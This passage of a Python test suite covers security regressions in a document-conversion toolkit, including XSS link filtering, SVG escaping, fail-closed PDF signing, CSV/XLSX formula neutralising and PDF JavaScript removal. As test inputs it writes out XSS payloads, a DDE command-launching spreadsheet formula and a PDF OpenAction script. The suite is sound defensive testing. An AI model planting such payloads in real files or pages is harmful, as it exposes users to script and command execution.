        txt_cb = d_cb[0].get_text()
        d_cb.close()
        assert "ceo@corp.vn" not in txt_cb
        assert "0912345678 VND" in txt_cb  # currency guard preserved on line 2
        assert "Lien he: [REDACTED]" in txt_cb or "Lien he:" in txt_cb and "0912345678 email" not in txt_cb

    def test_22_md_html_xss_chart_svg_escape_and_pfx_fail_closed(self, tmp_path, monkeypatch):
        """Regression tests for converter-1-6, docx-1-6, and converter-2-3."""
        import builtins
        import sys
        from pathlib import Path
        from types import ModuleType, SimpleNamespace
        from unittest.mock import patch
        from lxml import etree as LET
        import fitz

        from core.converter.md_compiler import markdown_to_html
        from core.docx.charts import generate_chart_svg
        from core.converter import pdf_security
        from core.converter.pdf_toolkit import crypto_sign_pdf

        # 1. converter-1-6: MD -> HTML blocks dangerous URL schemes, avoids double escaping, preserves inline code
        md_file = tmp_path / "xss_check.md"
        html_file = tmp_path / "xss_check.html"
        md_file.write_text(
            "\n\n".join(
                [
                    "[XSS1](javascript:alert(1))",
                    "[XSS2](java\tscript:alert(2))",
                    "[XSS3](java&#x0a;script:alert(3))",
                    "[XSS4](javascript&#58;alert(4))",
                    "[XSS5](data:text/html,<script>alert(5)</script>)",
                    "[XSS6](vbscript:msgbox(6))",
                    "[Query & Go](https://example.com/search?a=1&b=2&c=x)",
                    "Use `code *not_em* [link](https://x) <tag>` and [bad](`code`) end.",
                ]
            ),
            encoding="utf-8",
        )
        ok_html, out_html_path = markdown_to_html(str(md_file), html_path=str(html_file))
        assert ok_html is True
        html_text = Path(out_html_path).read_text(encoding="utf-8")
        low_html = html_text.lower()
        assert "javascript:" not in low_html
        assert "vbscript:" not in low_html
        assert 'href="data:' not in low_html
        assert '<a href="#">XSS1</a>' in html_text
        assert '<a href="#">XSS2</a>' in html_text
        assert '<a href="#">XSS3</a>' in html_text
        assert '<a href="#">XSS4</a>' in html_text
        assert '<a href="#">XSS5</a>' in html_text
        assert '<a href="#">XSS6</a>' in html_text
        assert '<a href="https://example.com/search?a=1&amp;b=2&amp;c=x">Query &amp; Go</a>' in html_text
        assert "&amp;amp;" not in html_text
        assert "<code>code *not_em* [link](https://x) &lt;tag&gt;</code>" in html_text
        assert '<a href="`code`">bad</a>' in html_text

        # 2. docx-1-6: SVG chart labels/titles are XML-escaped without breaking valid XML
        col_svg = generate_chart_svg(
            {
                "type": "column",
                "title": "Q1 & Q2 <script>alert(1)</script>",
                "categories": ["Cat<1>&A", 'Cat"2\''],
                "series": [{"name": "Series<svg onload=alert(1)> & 1", "values": [10, 20]}],
            }
        )
        pie_svg = generate_chart_svg(
            {
                "type": "pie",
                "title": "Pie <img src=x onerror=alert(1)> & %",
                "categories": ["Alpha<&>", "Beta>\"'"],
                "series": [{"name": "Share", "values": [35, 65]}],
            }
        )
        for svg_str in (col_svg, pie_svg):
            root = LET.fromstring(svg_str.encode("utf-8"))
            assert root.tag.endswith("svg")
            assert root.findall(".//{*}script") == []
            assert root.findall(".//{*}img") == []
            # Nested <svg> from injection payload must not exist
            assert len(root.findall(".//{*}svg")) == 0
        assert "Q1 &amp; Q2 &lt;script&gt;alert(1)&lt;/script&gt;" in col_svg
        assert "Series&lt;svg onload=alert(1)&gt; &amp; 1" in col_svg
        assert "Alpha&lt;&amp;&gt;" in pie_svg

        # 3. converter-2-3: crypto_sign_pdf fails closed when pfx_path is supplied
        pdf_src = tmp_path / "sign_src.pdf"
        d = fitz.open()
        p = d.new_page()
        p.insert_text((72, 72), "Unsigned source document")
        d.save(str(pdf_src))
        d.close()

        out_missing = tmp_path / "signed_missing.pdf"
        with pytest.raises(FileNotFoundError):
            crypto_sign_pdf(str(pdf_src), str(out_missing), pfx_path=str(tmp_path / "nonexistent.pfx"))
        assert not out_missing.exists()

        bad_pfx = tmp_path / "dummy.pfx"
        bad_pfx.write_bytes(b"not-a-valid-pfx")

        # 3a: Force ImportError for cryptography -> must raise RuntimeError, not HMAC seal
        real_import = builtins.__import__

        def _block_cryptography(name, globals=None, locals=None, fromlist=(), level=0):
            if name == "cryptography" or name.startswith("cryptography."):
                raise ImportError("mocked missing cryptography")
            return real_import(name, globals, locals, fromlist, level)

        out_nocrypto = tmp_path / "signed_nocrypto.pdf"
        with monkeypatch.context() as mp:
            mp.setattr(builtins, "__import__", _block_cryptography)
            with pytest.raises(RuntimeError, match="cryptography"):
                crypto_sign_pdf(str(pdf_src), str(out_nocrypto), pfx_path=str(bad_pfx), pfx_password="pw")
        assert not out_nocrypto.exists()

        # 3b: Mock cryptography package to test empty key/cert, bad password, and _build_pkcs7 empty fallback guard
        crypto_mod = ModuleType("cryptography")
        hazmat_mod = ModuleType("cryptography.hazmat")
        prim_mod = ModuleType("cryptography.hazmat.primitives")
        hashes_mod = ModuleType("cryptography.hazmat.primitives.hashes")
        ser_mod = ModuleType("cryptography.hazmat.primitives.serialization")
        pkcs12_mod = ModuleType("cryptography.hazmat.primitives.serialization.pkcs12")
        pkcs7_mod = ModuleType("cryptography.hazmat.primitives.serialization.pkcs7")
        x509_mod = ModuleType("cryptography.x509")
        oid_mod = ModuleType("cryptography.x509.oid")

        ser_mod.Encoding = SimpleNamespace(DER="DER")
        oid_mod.NameOID = SimpleNamespace(COMMON_NAME="2.5.4.3")
        hashes_mod.SHA256 = lambda: "SHA256"
        pkcs7_mod.PKCS7Options = SimpleNamespace(DetachedSignature="Detached", Binary="Binary")

        crypto_mod.hazmat = hazmat_mod
        crypto_mod.x509 = x509_mod
        hazmat_mod.primitives = prim_mod
        prim_mod.hashes = hashes_mod
        prim_mod.serialization = ser_mod
        ser_mod.pkcs12 = pkcs12_mod
        ser_mod.pkcs7 = pkcs7_mod
        x509_mod.oid = oid_mod

        with monkeypatch.context() as mp:
            for mod_name, mod_obj in (
                ("cryptography", crypto_mod),
                ("cryptography.hazmat", hazmat_mod),
                ("cryptography.hazmat.primitives", prim_mod),
                ("cryptography.hazmat.primitives.hashes", hashes_mod),
                ("cryptography.hazmat.primitives.serialization", ser_mod),
                ("cryptography.hazmat.primitives.serialization.pkcs12", pkcs12_mod),
                ("cryptography.hazmat.primitives.serialization.pkcs7", pkcs7_mod),
                ("cryptography.x509", x509_mod),
                ("cryptography.x509.oid", oid_mod),
            ):
                mp.setitem(sys.modules, mod_name, mod_obj)

            # Subcase 1: missing private key or certificate in PFX -> ValueError
            pkcs12_mod.load_key_and_certificates = lambda data, pwd: (None, None, [])
            out_nokey = tmp_path / "signed_nokey.pdf"
            with pytest.raises(ValueError, match="private key"):
                crypto_sign_pdf(str(pdf_src), str(out_nokey), pfx_path=str(bad_pfx), pfx_password="pw")
            assert not out_nokey.exists()

            # Subcase 2: invalid PFX password exception propagates from _build_pkcs7_signature_hex
            def _raise_bad_pw(data, pwd):
                raise ValueError("Invalid MAC / wrong PKCS12 password")

            pkcs12_mod.load_key_and_certificates = _raise_bad_pw
            with pytest.raises(ValueError, match="wrong PKCS12 password"):
                pdf_security._build_pkcs7_signature_hex(b"payload", str(bad_pfx), "bad", 2048)

            # Subcase 3: preflight passes, _build_pkcs7_signature_hex returns empty -> RuntimeError & no half-signed file
            fake_cert = SimpleNamespace(
                public_bytes=lambda enc: b"\x30\x03\x02\x01\x01",
                serial_number=0x1234,
                subject=SimpleNamespace(get_attributes_for_oid=lambda oid: [SimpleNamespace(value="Fake Test CN")]),
            )
            pkcs12_mod.load_key_and_certificates = lambda data, pwd: ("FAKE_PK", fake_cert, [])
            out_patch_fail = tmp_path / "signed_patch_fail.pdf"
            with patch("core.converter.pdf_security._build_pkcs7_signature_hex", return_value=("", None, None)):
                with pytest.raises(RuntimeError, match="refusing"):
                    crypto_sign_pdf(str(pdf_src), str(out_patch_fail), pfx_path=str(bad_pfx), pfx_password="pw")
            assert not out_patch_fail.exists()

    def test_23_csv_xlsx_dde_neutralize_crypto_acroform_pdfa_and_flatten_loud_fail(self, tmp_path):
        """Verifies converter-1-7, converter-2-4, converter-2-8, and converter-2-9."""
        import csv
        import openpyxl
        import pymupdf as fitz
        from unittest.mock import patch
        from core.converter.html_data import tabular_to_xlsx, xlsx_to_csv_or_json
        from core.converter.pdf_toolkit import convert_to_pdfa, crypto_sign_pdf, flatten_and_sanitize_pdf

        # 1. converter-1-7: Neutralize CSV/JSON <-> XLSX formula/DDE injection per ERR_SEC_002
        bad_csv = tmp_path / "payload.csv"
        bad_csv.write_text("Name,Cmd\nAlice,\"=cmd|'/C calc'!A0\"\nBob,+SUM(1,2)\n", encoding="utf-8")
        xlsx_out = tmp_path / "safe.xlsx"
        ok_x, _ = tabular_to_xlsx(str(bad_csv), str(xlsx_out))
        assert ok_x is True
        wb = openpyxl.load_workbook(str(xlsx_out))
        assert str(wb.active["B2"].value).startswith("'")
        assert str(wb.active["B3"].value).startswith("'")
        # Inject an unescaped formula string directly and verify xlsx_to_csv_or_json neutralizes CSV output
        wb.active["B4"] = "=cmd|'/C calc'!A1"
        raw_xlsx = tmp_path / "raw_formula.xlsx"
        wb.save(str(raw_xlsx))
        wb.close()
        csv_out = tmp_path / "exported.csv"
        ok_c, _ = xlsx_to_csv_or_json(str(raw_xlsx), str(csv_out), ".csv")
        assert ok_c is True
        with open(str(csv_out), "r", encoding="utf-8-sig", newline="") as cf:
            rows = list(csv.reader(cf))
        assert any(cell.startswith("'=cmd") for r in rows for cell in r)

        # 2. converter-2-4: crypto_sign_pdf escapes backslashes/parens and preserves existing AcroForm fields
        form_pdf = tmp_path / "acro.pdf"
        doc = fitz.open()
        p = doc.new_page()
        w = fitz.Widget()
        w.field_type = fitz.PDF_WIDGET_TYPE_TEXT
        w.field_name = "keep_me"
        w.rect = fitz.Rect(40, 40, 200, 70)
        p.add_widget(w)
        doc.save(str(form_pdf))
        doc.close()

        signed_form = tmp_path / "acro_signed.pdf"
        sig_res = crypto_sign_pdf(
            str(form_pdf),
            str(signed_form),
            signer_name=r"C:\Corp (Signer)",
            reason=r"Audit\Pass (OK)",
            location=r"HN\VN (HQ)",
        )
        assert sig_res["success"] is True
        doc_chk = fitz.open(str(signed_form))
        try:
            cat_obj = doc_chk.xref_object(doc_chk.pdf_catalog())
            assert r"C:\\Corp \(Signer\)" in doc_chk.xref_object(sig_res["sig_xref"])
            widget_names = [wg.field_name for wg in doc_chk[0].widgets()]
            assert "keep_me" in widget_names
            assert "AcroForm" in cat_obj
        finally:
            doc_chk.close()

        # 3. converter-2-8: convert_to_pdfa removes nested inline /S /Launch while preserving benign /JSON-like keys
        nested_pdf = tmp_path / "nested_action.pdf"
        doc_n = fitz.open()
        doc_n.new_page().insert_text((72, 72), "PDF/A Test")
        cat_n = doc_n.pdf_catalog()
        doc_n.xref_set_key(cat_n, "OpenAction", "<< /S /JavaScript /JS (app.alert(1)) >>")
        doc_n.xref_set_key(cat_n, "JSONMeta", "<< /Tag 1 >>")
        doc_n.save(str(nested_pdf))
        doc_n.close()

        pdfa_out = tmp_path / "clean_pdfa.pdf"
        res_pa = convert_to_pdfa(str(nested_pdf), str(pdfa_out))
        assert res_pa["success"] is True
        doc_pa = fitz.open(str(pdfa_out))
        try:
            cat_pa = doc_pa.xref_object(doc_pa.pdf_catalog())
            assert "/JavaScript" not in cat_pa
            assert "/JSONMeta" in cat_pa
        finally:
            doc_pa.close()

        # 4. converter-2-9: flatten_and_sanitize_pdf supports src == dest and fails loudly if doc.bake fails
        same_pdf = tmp_path / "same.pdf"
        doc_s = fitz.open()
        doc_s.new_page().insert_text((72, 72), "Same Path Test")
        doc_s.save(str(same_pdf))
        doc_s.close()
        res_same = flatten_and_sanitize_pdf(str(same_pdf), str(same_pdf), flatten_vector=True, sanitize_metadata=False)
        assert res_same["success"] is True
        with patch.object(fitz.Document, "bake", side_effect=RuntimeError("bake broken")):
            with pytest.raises(RuntimeError, match="doc.bake"):
                flatten_and_sanitize_pdf(str(same_pdf), str(tmp_path / "fail.pdf"), flatten_vector=True)
